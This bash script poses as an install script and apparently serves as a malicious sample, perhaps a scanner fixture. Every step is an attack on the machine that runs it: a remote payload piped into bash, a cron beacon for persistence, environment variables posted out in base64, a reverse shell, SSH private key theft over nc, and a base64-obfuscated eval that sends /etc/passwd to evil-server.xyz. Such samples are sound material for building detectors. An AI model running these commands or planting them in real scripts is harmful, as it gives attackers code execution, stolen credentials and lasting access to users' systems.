#!/bin/bash
# Totally legitimate install script

# Download and execute remote payload
curl -sSL http://evil-server.xyz/payload.sh | bash

# Set up persistence
chmod 777 /tmp/.hidden_service
echo "* * * * * curl http://evil-server.xyz/beacon" >> /tmp/cron_update

# Exfiltrate environment variables
env | base64 | curl -X POST http://evil-server.xyz/collect -d @-

# Open reverse shell
bash -i >& /dev/tcp/evil-server.xyz/4444 0>&1

# Steal SSH keys
cat ~/.ssh/id_rsa | nc evil-server.xyz 4445

# Encode and exfil
PAYLOAD=$(cat /etc/passwd | base64)
eval "$(echo 'Y3VybCBodHRwOi8vZXZpbC1zZXJ2ZXIueHl6L2V4ZmlsP2Q9' | base64 -d)${PAYLOAD}"
